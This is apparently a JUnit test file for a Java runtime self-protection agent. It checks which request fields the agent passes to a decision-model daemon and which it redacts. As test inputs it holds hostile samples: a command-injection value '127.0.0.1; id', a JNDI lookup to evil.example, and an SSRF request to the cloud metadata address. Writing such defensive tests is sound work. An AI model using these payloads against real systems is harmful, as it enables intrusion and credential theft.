package io.ohmyrasp.agent.java8;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import io.ohmyrasp.agent.backport.ControlAccess;
import io.ohmyrasp.agent.semantic.SemanticBrokerClient;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.InetSocketAddress;
import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.attribute.PosixFilePermissions;
import java.util.Collections;
import java.util.Enumeration;
import java.util.LinkedHashMap;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.function.Executable;
import org.junit.jupiter.api.io.TempDir;

/** What a backport tells the daemon about a request, for the decision model and for the event the daemon writes. */
final class Java8DecisionModelTest {
  private static final String TOKEN = "decision-token";
  private static final String NONCE = "server-nonce-0123456789";
  private static final String EVALUATE = "/api/decision/evaluate";
  private static final String OBSERVE = "/api/decision/observe";
  /** No rule decides on it; the comment makes the agent ask the model. */
  private static final String SQL = "SELECT * FROM accounts WHERE status = 'pending' /* probe */";

  @TempDir Path dir;
  /** The last body the daemon read on each path. */
  private final Map<String, String> sent = new ConcurrentHashMap<String, String>();
  private HttpServer daemon;

  @BeforeEach
  void startDaemon() throws Exception {
    System.setProperty("ohmyrasp.java8.log", dir.resolve("events.jsonl").toString());
    for (int i = 0; i < 1024; i++) Java8RaspHooks.afterHttpRequest();
    daemon = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
    daemon.createContext("/api/decision/challenge", new HttpHandler() {
      @Override public void handle(HttpExchange exchange) throws IOException {
        String capabilities = "enc-v2,observe-v1";
        exchange.getResponseHeaders().set("X-OhMyRasp-Server-Nonce", NONCE);
        exchange.getResponseHeaders().set("X-OhMyRasp-Capabilities", capabilities);
        exchange.getResponseHeaders().set("X-OhMyRasp-Server-Proof", SemanticBrokerClient.computeChallengeProof(
            TOKEN, exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce"), NONCE, capabilities));
        exchange.getResponseHeaders().set("Content-Length", "0");
        exchange.sendResponseHeaders(200, -1);
        exchange.close();
      }
    });
    answer(EVALUATE, 200, "{\"schema_version\":1,\"probability\":0.1,\"decision\":\"allow\",\"provider\":\"jev\","
        + "\"model\":\"m\",\"cached\":false,\"degraded\":false}");
    answer(OBSERVE, 202, "{\"schema_version\":1,\"accepted\":true,\"observation_id\":\"$ID\",\"reason\":\"queued\"}");
    daemon.start();
    Path broker = Files.createFile(dir.resolve("decision-broker.json"),
        PosixFilePermissions.asFileAttribute(PosixFilePermissions.fromString("rw-------")));
    write(broker, "{\"endpoint\":\"http://127.0.0.1:" + daemon.getAddress().getPort() + EVALUATE + "\",\"token\":\""
        + TOKEN + "\"}");
  }

  @AfterEach
  void stopDaemon() {
    Java8RaspHooks.afterHttpRequest();
    ControlAccess.poll(dir.resolve("no-control-file.json"));
    System.clearProperty("ohmyrasp.java8.log");
    daemon.stop(0);
  }

  @Test
  void anObservationNamesThePeerForItsEventAndTheModelIsNotTold() throws Exception {
    // This one first: it makes the client ready, and an observation has 150 ms.
    String evaluated = sentFor("block", EVALUATE);
    assertTrue(evaluated.contains("\"uri\":\"/api/workflow\""), evaluated);
    assertFalse(evaluated.contains("203.0.113.7"), evaluated);

    String observed = sentFor("monitor", OBSERVE);
    assertTrue(observed.contains("\"remote_addr\":\"203.0.113.7\",\"hook\":\"sql\""), observed);
  }

  /** The first twelve in the request's order, credentials redacted: SemanticHooksIntegrationTest has the same. */
  @Test
  void theModelIsToldTheHeadersThePrimaryTells() throws Exception {
    String evaluated = sentFor("block", EVALUATE);
    assertTrue(evaluated.contains("\"headers\":{\"x-api-version\":\"2026-12\","
        + "\"authorization\":\"Bearer [redacted]\",\"cookie\":\"[redacted]\",\"x-3\":\"3\",\"x-4\":\"4\",\"x-5\":\"5\","
        + "\"x-6\":\"6\",\"x-7\":\"7\",\"x-8\":\"8\",\"x-9\":\"9\",\"x-10\":\"10\",\"x-11\":\"11\"}"), evaluated);
  }

  /** On a request with a body: the rule's own details and the one field it matched. SemanticHooksIntegrationTest's. */
  @Test
  void aFindingOnAFormNamesTheFieldItMatchedAndNoOther() throws Exception {
    String told = sentOn(new Java8RequestBodyTest.FormRequest("/app/ping", "note", "hunter2-Secret")
        .field("host", "127.0.0.1; id"), PING);
    assertTrue(told.contains("\"sink_payload\":\"{decision_basis=request_shell_syntax, input_field=host, "
        + "input_value=127.0.0.1; id, operand=command, 24 chars}\""), told);
    assertTrue(told.contains("\"uri\":\"/app/ping\""), told);
    assertTellsNone(told, "note", "hunter2", "echo");
    assertTrue(told.contains("\"parameters\":{}"), told);
  }

  @Test
  void aFindingOnAJsonBodyNamesTheFieldItMatchedAndNoOther() throws Exception {
    final byte[] body = "{\"note\":\"hunter2-Secret\",\"host\":\"127.0.0.1; id\"}".getBytes(StandardCharsets.UTF_8);
    String told = sentOn(new Java8RequestBodyTest.BodyRequest("/app/ping", "application/json", body.length),
        new Executable() {
          @Override public void execute() throws Throwable {
            Object token = Java8RaspHooks.enterBodyRead(body);
            Java8RaspHooks.exitBodyRead(body.length, token, body, 0);
            PING.execute();
          }
        });
    assertTrue(told.contains("input_field=host, input_value=127.0.0.1; id, operand="), told);
    assertTellsNone(told, "note", "hunter2", "echo");
  }

  @Test
  void aFieldNamedLikeACredentialShowsTheMarker() throws Exception {
    String told = sentOn(new Java8RequestBodyTest.FormRequest("/app/ping", "password", "127.0.0.1; id"), PING);
    assertTrue(told.contains("input_value=[redacted]"), told);
    assertTellsNone(told, "127.0.0.1", "echo");
  }

  @Test
  void aParameterWithSeveralValuesIsToldWithAllOfThem() throws Exception {
    String told = sentOn(new QueryRequest("host=10.0.0.1&host=127.0.0.1;%20id").parameter("host", "10.0.0.1", "127.0.0.1; id"),
        PING);
    assertTrue(told.contains("\"parameters\":{\"host\":\"10.0.0.1,127.0.0.1; id\"}"), told);
  }

  /** The value a request rule decides on goes to the model no more than it goes into the rule's own details. */
  @Test
  void theValueARequestRuleDecidedOnIsWithheld() throws Exception {
    String jndi = "${jndi:ldap://evil.example/a}";
    String told = sentOn(new QueryRequest("page=2&q=" + java.net.URLEncoder.encode(jndi, "UTF-8"))
        .parameter("page", "2").parameter("q", jndi).header("x-api-version", jndi), NOTHING);
    assertTrue(told.contains("request_jndi_lookup"), told);
    assertTrue(told.contains("\"query\":\"page=2&q=[redacted]\""), told);
    assertTrue(told.contains("\"parameters\":{\"page\":\"2\",\"q\":\"[redacted]\"}"), told);
    assertTrue(told.contains("\"x-api-version\":\"[redacted]\""), told);
    assertFalse(told.contains("evil.example"), told);
  }

  /**
   * An exchange one request submitted, run by a thread that serves another: the model and the event are told nothing
   * of the other request, whose field here has the same value. Run by its own request's thread, the field is named.
   */
  @Test
  void anExchangeOfAnEarlierRequestIsToldWithNothingOfTheRequestItsThreadServes() throws Exception {
    final URI metadata = URI.create("http://169.254.169.254/latest/meta-data/");
    final Object carried = new Object();
    Executable submit = new Executable() {
      @Override public void execute() {
        Java8RaspHooks.captureHttpSubmission(carried, metadata);
      }
    };
    final Executable run = new Executable() {
      @Override public void execute() {
        Java8RaspHooks.beforeHttpExchange(carried, new Object(), metadata);
      }
    };
    final Executable both = new Executable() {
      @Override public void execute() throws Throwable {
        Java8RaspHooks.captureHttpSubmission(carried, metadata);
        run.execute();
      }
    };
    decide(new Java8RequestBodyTest.FormRequest("/first", "feed", metadata.toString()), submit);
    String told = sentOn(new Java8RequestBodyTest.FormRequest("/second", "other", metadata.toString()), run);
    assertTrue(told.contains("ssrf"), told);
    assertTellsNone(told, "input_field", "input_value", "other", "/second", "169.254");
    String event = new String(Files.readAllBytes(dir.resolve("events.jsonl")), StandardCharsets.UTF_8);
    assertTrue(event.contains("ssrf"), event);
    assertTellsNone(event, "input_field", "other", "/second");

    told = sentOn(new Java8RequestBodyTest.FormRequest("/first", "feed", metadata.toString()), both);
    assertTrue(told.contains("input_field=feed"), told);
    assertTrue(told.contains("\"uri\":\"/first\""), told);
  }

  private static final Executable NOTHING = new Executable() {
    @Override public void execute() {}
  };
  /** The application puts the field {@code host} into a shell command. */
  private static final Executable PING = new Executable() {
    @Override public void execute() {
      Java8RaspHooks.beforeProcessBuilderStart(new ProcessBuilder("sh", "-c", "echo 127.0.0.1; id"));
    }
  };

  private static void assertTellsNone(String told, String... words) {
    for (String word : words) assertFalse(told.contains(word), "tells " + word + ": " + told);
  }

  /** A GET with a query string and the parameters its container read from it. */
  public static final class QueryRequest {
    private final String query;
    private final Map<String, String[]> parameters = new LinkedHashMap<String, String[]>();
    private final Map<String, String> headers = new LinkedHashMap<String, String>();

    QueryRequest(String query) {
      this.query = query;
    }

    QueryRequest parameter(String name, String... values) {
      parameters.put(name, values);
      return this;
    }

    QueryRequest header(String name, String value) {
      headers.put(name, value);
      return this;
    }

    public String getMethod() { return "GET"; }
    public String getRequestURI() { return "/app/ping"; }
    public String getQueryString() { return query; }
    public Map<String, String[]> getParameterMap() { return parameters; }
    public Enumeration<String> getHeaderNames() { return Collections.enumeration(headers.keySet()); }
    public String getHeader(String name) { return headers.get(name); }
  }

  /** A servlet request that names its peer and has fourteen headers. */
  public static final class PeerRequest {
    private final Map<String, String> headers = new LinkedHashMap<String, String>();

    PeerRequest() {
      headers.put("X-Api-Version", "2026-12");
      headers.put("Authorization", "Bearer hunter2-Secret");
      headers.put("Cookie", "JSESSIONID=0123456789ABCDEF");
      for (int i = 3; i < 14; i++) headers.put("X-" + i, String.valueOf(i));
    }

    public String getMethod() { return "POST"; }
    public String getRequestURI() { return "/api/workflow"; }
    public String getRemoteAddr() { return "203.0.113.7"; }
    public Enumeration<String> getHeaderNames() { return Collections.enumeration(headers.keySet()); }
    public String getHeader(String name) { return headers.get(name); }
  }

  /** What the daemon reads when the model is asked about the finding that {@code attack} on {@code request} makes. */
  private String sentOn(Object request, Executable attack) throws Exception {
    sent.clear();
    decide(request, attack);
    String body = sent.get(EVALUATE);
    assertTrue(body != null, "the model was not asked");
    return body;
  }

  /** Runs {@code attack} in {@code request} with the model asked about findings; it allows each one. */
  private void decide(Object request, Executable attack) throws Exception {
    Path control = dir.resolve("control.json");
    write(control, "{\"mode\":\"block\",\"decision_model\":{\"enabled\":true,\"timeout_ms\":1500,"
        + "\"trigger_mode\":\"adjudicate_findings\"}}");
    ControlAccess.poll(control);
    Java8RaspHooks.beforeHttpRequest(request);
    try {
      if (request instanceof Java8RequestBodyTest.FormRequest) ((Java8RequestBodyTest.FormRequest) request).ask();
      attack.execute();
    } catch (Exception | Error failure) {
      throw failure;
    } catch (Throwable failure) {
      throw new AssertionError(failure);
    } finally {
      Java8RaspHooks.afterHttpRequest();
    }
  }

  /** What the daemon reads on {@code path} when a request reaches a statement the model is asked about. */
  private String sentFor(String mode, String path) throws Exception {
    Path control = dir.resolve("control.json");
    write(control, "{\"mode\":\"" + mode + "\",\"decision_model\":{\"enabled\":true,\"timeout_ms\":1500}}");
    ControlAccess.poll(control);
    Java8RaspHooks.beforeHttpRequest(new PeerRequest());
    try {
      Java8RaspHooks.beforeSqlStatement(SQL);
    } finally {
      Java8RaspHooks.afterHttpRequest();
    }
    String body = sent.get(path);
    assertTrue(body != null, "nothing was sent to " + path + ": " + sent);
    return body;
  }

  private static void write(Path file, String text) throws IOException {
    Files.write(file, text.getBytes(StandardCharsets.UTF_8));
  }

  private void answer(final String path, final int status, final String template) {
    daemon.createContext(path, new HttpHandler() {
      @Override public void handle(HttpExchange exchange) throws IOException {
        String client = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Client-Nonce");
        String server = exchange.getRequestHeaders().getFirst("X-OhMyRasp-Server-Nonce");
        SemanticBrokerClient.ExchangeKeys keys = SemanticBrokerClient.deriveExchangeKeys(TOKEN, client, server);
        String body = new String(SemanticBrokerClient.hmacCtrXor(keys.encReqKey, read(exchange.getRequestBody())),
            StandardCharsets.UTF_8);
        sent.put(path, body);
        String id = body.replaceFirst("(?s).*?\"observation_id\":\"([^\"]*)\".*", "$1");
        byte[] reply = SemanticBrokerClient.hmacCtrXor(keys.encResKey,
            template.replace("$ID", id).getBytes(StandardCharsets.UTF_8));
        exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
        exchange.getResponseHeaders().set("X-OhMyRasp-Enc", SemanticBrokerClient.PROTOCOL_ENC_V2);
        exchange.getResponseHeaders().set("X-OhMyRasp-Response-Proof",
            SemanticBrokerClient.computeResponseProof(keys.macKey, status, path, client, server, reply));
        exchange.sendResponseHeaders(status, reply.length);
        exchange.getResponseBody().write(reply);
        exchange.close();
      }
    });
  }

  private static byte[] read(InputStream in) throws IOException {
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    byte[] buffer = new byte[4096];
    for (int n; (n = in.read(buffer)) >= 0; ) out.write(buffer, 0, n);
    return out.toByteArray();
  }
}
